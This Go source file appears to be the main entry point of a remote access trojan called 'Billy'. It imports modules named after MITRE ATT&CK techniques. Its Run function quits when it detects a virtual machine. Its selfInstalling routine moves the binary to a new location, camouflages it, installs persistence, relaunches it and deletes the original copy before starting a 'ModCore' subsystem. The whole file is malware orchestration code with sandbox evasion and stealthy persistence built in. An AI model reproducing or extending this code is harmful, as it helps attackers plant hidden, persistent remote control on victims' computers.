package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/MITRE/virtualization"
	"Billy/agent/internal/dependencies"
	"Billy/agent/internal/logger"
	"Billy/agent/internal/modcore"
	"context"
	"fmt"
	"log/slog"
	"os"
)

func Run() {
	logger.Setup()

	if !virtualization.New().Check() {
		os.Exit(0)
	}

	if !persistence.New().CheckExists() {
		if err := selfInstalling(); err != nil {
			slog.Error(fmt.Sprintf("self installation failed: %v", err))
		}
		os.Exit(0)
	}

	defer func() {
		if r := recover(); r != nil {
			slog.Error(fmt.Sprintf("panic recovered: %v", r))
		}
	}()

	deps, _ := dependencies.NewDependencies()

	defer deps.Close()

	guardprocesses.New().BackgroundTasks()

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	modCoreService := modcore.New(deps)

	slog.Info("Starting ModCore subsystem...")
	if err := modCoreService.Start(ctx); err != nil {
		slog.Error(fmt.Sprintf("Critical error in ModCore: %v", err))
	}
}

func selfInstalling() error {
	originalPath, err := os.Executable()
	if err != nil {
		return fmt.Errorf("cannot resolve self path: %w", err)
	}

	masq := masquerading.New()

	newPath, err := masq.Relocate()
	if err != nil {
		return err
	}

	if err := masq.Camouflage(newPath); err != nil {
		slog.Warn(fmt.Sprintf("camouflage failed: %v", err))
	}

	if err := persistence.New().Setup(); err != nil {
		return err
	}

	if err := relaunch(newPath); err != nil {
		return err
	}

	return cleanupOriginal(originalPath)
}
